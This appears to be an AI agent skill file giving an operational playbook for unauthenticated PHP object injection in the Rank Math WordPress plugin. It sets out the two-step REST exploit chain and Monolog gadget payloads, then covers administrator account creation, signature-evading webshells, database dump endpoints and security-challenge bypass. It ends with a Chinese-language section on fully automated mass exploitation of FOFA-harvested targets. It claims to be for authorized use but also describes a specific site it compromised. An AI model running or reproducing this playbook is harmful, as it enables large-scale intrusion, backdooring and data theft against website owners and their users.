---
name: wp-rankmath-inject
description: Invoke when a WordPress target exposes the Rank Math SEO REST namespace (rankmath/v1) with plugin version <= 1.0.228 (or <= 1.0.231 family), giving unauthenticated PHP object injection via updateSchemas/updateMeta. Covers the full Monolog POP chain (plain and WP-Rocket Mozart-prefixed namespaces), KSES/magic-quote payload constraints, no-exec processor chains, admin creation via wp_insert_user, wpdb credential-free queries, Imunify360/Cloudflare challenge delivery, low-profile webshell placement, a one-shot rce.sh RCE channel, and a resumable batch runner (wp_rm_batch.py) for large authorized asset lists.
---

# wp-rankmath-inject (unauthenticated PHP object injection to RCE)

Only for **authorized** targets. Proven end-to-end on vccpay.cc (Cloudways, PHP 7.4.33, WP 7.1.5, Rank Math 1.0.228, WP-Rocket with Monolog 1.26.1): unauth RCE + admin account creation + full DB read.

## 1. Preconditions

1. `POST /wp-json/rankmath/v1/updateSchemas` returns 200 with `{"new-1":<meta_id>}` **unauthenticated** (CVE-2024-9161 family, `get_user_permissions_check` only checks a plugin setting).
2. A plugin shipping **Monolog 1.x** is autoloadable. WP-Rocket <= 3.15 bundles `monolog/monolog 1.26.1` unprefixed (`Monolog\Handler\...`); WP-Rocket 3.16+ ships a Mozart-prefixed build (`WP_Rocket\Dependencies\Monolog\Handler\...`). The generator takes the namespace as an optional trailing argument and the batch runner probes both by default. If neither class is loaded, the POP is a dead incomplete object.
3. Delivery context: on Imunify360/`wssplashchk` targets, both POSTs must go through the **same browser client that cleared the challenge** (CDP Chrome). Naked curl from another egress gets challenge pages or 403; the challenge also re-arms after a burst of requests, so re-solve between batches.

## 2. The chain

```
STEP 1  POST /wp-json/rankmath/v1/updateSchemas
        body: {"objectType":"user","objectID":1,"schemas":{"new-1":"<serialized>"}}
        -> {"new-1":<meta_id>}          (serialized object stored in usermeta)

STEP 2  POST /wp-json/rankmath/v1/updateMeta
        body: {"objectType":"user","objectID":1,
               "meta":{"rank_math_delete_schema-<meta_id>":"1"}}
        -> update_metadata() delete-branch calls get_metadata_by_mid() +
           maybe_unserialize(meta_value)  ->  POP fires
```

- `objectID` can be any valid user/term ID; only the meta_id matters for step 2.
- The object is stored via `add_metadata`, which runs `wp_unslash()` — it eats one backslash level.
- The value passes through `wp_kses_post_deep()` before storage.

## 3. Payload constraints (all encoded in scripts/gen_payload.php)

- **NUL bytes**: KSES strips `\0`, so protected-prop serialization (`\0*\0prop`) breaks lengths. Serialize every gadget property as **public** — unserialize maps public names onto the real (protected) props and methods still read them.
- **Backslashes**: `wp_unslash()` on the stored value strips one level. Pre-double every backslash in the serialized string; `json_encode` then escapes each, PHP receives two, unslash leaves one.
- **`>` is poison**: `wp_kses_post` turns a bare `>` into `&gt;`, changing byte lengths and silently corrupting the serialized string (unserialize fails, no error). Keep payloads and args free of `>`; use `|`, spaces, `()` freely.
- **Fatal-before-destructor trap**: after unserialize, RankMath does `$schema['metadata']['shortcode']` — a bare Monolog object throws `Cannot use object as array` at class-shared.php:153 and **`__destruct` never runs**. Wrap the gadget in an `ArrayObject` (implements ArrayAccess) so the REST call completes 200 and destructors fire at shutdown.
- **FingersCrossedHandler factory**: `getHandler(array $record)` is type-hinted array; the callable receives `($record, $fch)` — so only userland functions that accept an array (e.g. `wp_insert_user`) work directly. For unary PHP functions use the SyslogUdp processors chain instead.
- **Extra-arg trick**: `printf`/`var_dump` etc. receive `($record, $fchObject)`; `printf` silently prints nothing when arg2 is an object — use two-step chains (`current,<fn>`) or functions tolerant of arg2 (`var_dump`, `sleep`, `readfile`, `scandir+var_dump`).

## 4. Exec when exec-family is disabled (Cloudways default)

`disable_functions` on Cloudways kills `exec/shell_exec/system/passthru/popen/proc_open/pcntl_exec/putenv` and all `posix_*`, but the Monolog **processors chain** is `call_user_func($proc, $record)` — any unary PHP function still runs:

- `chain current,<fn>:<arg>` — e.g. `printf` (echo), `readfile` (dump file to response), `var_dump`, `scandir`+`var_dump` (dir list), `fileperms`+`decoct`+`var_dump`, `phpinfo`.
- `current,shell_exec,printf` — if `shell_exec` survives, gives command output inline.
- `sleep <n>` — destructor-liveness probe (response delay = chain fired).
- `user <login> <pass> <email>` — calls `wp_insert_user($record_array)` → **administrator account**, then log into /wp-admin and use the plugin uploader for a full PHP foothold.

Generate with `scripts/gen_payload.php <mode...>`; stdout = STEP1 body, stderr = STEP2 body template.

## 5. Post-RCE helpers (templates/)

Upload as a mini plugin-zip through the now-authenticated admin (`/wp-admin/update.php?action=upload-plugin`), trigger everything via PATH_INFO (`/wp-content/plugins/<dir>/<file>.php/x?...`):

- `templates/wr.php` — write-file helper (`?k&p&d` base64), prints `error_get_last` for quota/permission diagnosis.
- `templates/dbq.php` — SQL endpoint via `$wpdb->get_results`; **stripslashes** the query because WordPress magic-quotes all of `$_GET` (raw quotes in SQL get escaped and MariaDB syntax-errors otherwise).
- `templates/webshell-lowkey.php` — 404-disguised shell with exec fn built by string concat (`'shell'.'_'.'exec'`) to dodge Imunify360 signatures. **Place in the site docroot, not wp-content/uploads** — a classic `eval`-shell in uploads gets signature-scanned and 503-blocked within minutes (observed on vccpay.cc).

Cross-app lateral movement on Cloudways is ACL-blocked (per-app `setfacl`): other apps' webroots and `/etc/nginx/sites-enabled/*` (mode 640) are unreadable even from a compromised sibling. Enumerate neighbors via `/etc/hosts` app IDs -> `https://wordpress-<server>-<id>.cloudwaysapps.com` redirects.

## 6. Pitfalls observed

- The challenge re-arms after ~10+ fast REST calls; mid-batch 403/503 means re-solve in the browser, not a broken exploit.
- Transient `file_put_contents` failures (returns false, `ERR=none`) on some FPM workers — retry the same request on another worker.
- Rank Math's `update_schemas` KSES-sanitizes the schema; a raw serialized **string** survives `sanitize_schema_type` untouched (isset on string offset is false), but `wp_kses_post_deep` still runs over it — hence the constraints above.
- If the response is a bare 500 right after step 1, the object unserialized but the array-access fatal fired — your payload lost the ArrayObject wrapper.

## 7. 批量 / 现成 RCE 通道

- `scripts/rce.sh BASE chain|sleep|user ... [NS]`：两步 REST 直接打，STEP2 响应即回显；`PROXY`/`OBJECTID`/`COOKIE` 适配代理、作者 ID、挑战 Cookie；`CDP_PORT=9402` 时改走已过挑战的浏览器上下文（`rce_cdp.py`），Imunify bot-protection 拦截自动化 POST 的站必须用这个模式。
- `scripts/wp_rm_batch.py scan|run --targets list.txt`：批量指纹 → 双命名空间 sleep 探针 → 建管理员 → 登录 → 插件上传（`shell.php`+`wr.php`+`dbq.php`）→ DB 摘要；产物 `out/<domain>.json` + `summary.csv`，`--resume` 可续跑。
- `scripts/wp_auto_shell.py`：全自动流水线（FOFA 卡密拉目标 → 工作台入库 → scan → 命中自动 run → shell/DB 报告），一条命令跑完；工作台侧另有 `fofa` MCP（`mcp__fofa__fofa_import_wp`）与 `skills/wp-auto-shell` 技能。
- 10k 级流程、代理分片、`--cdp-port` challenge 串行车道与状态码含义见 `BATCH.md`。
- 批量写操作前先 `scan` 出 `vulnerable` 清单，避免对无关站点留 usermeta。

## 8. Cleanup

- Remove created admin (wp_users ID), `rank_math_schema_`/`rank_math_shortcode_schema_` usermeta rows, helper plugins, and the webshell file (`?p=KEY&w=<path>&d=` overwrite with `<?php //` then unlink via plugin, or WP admin).
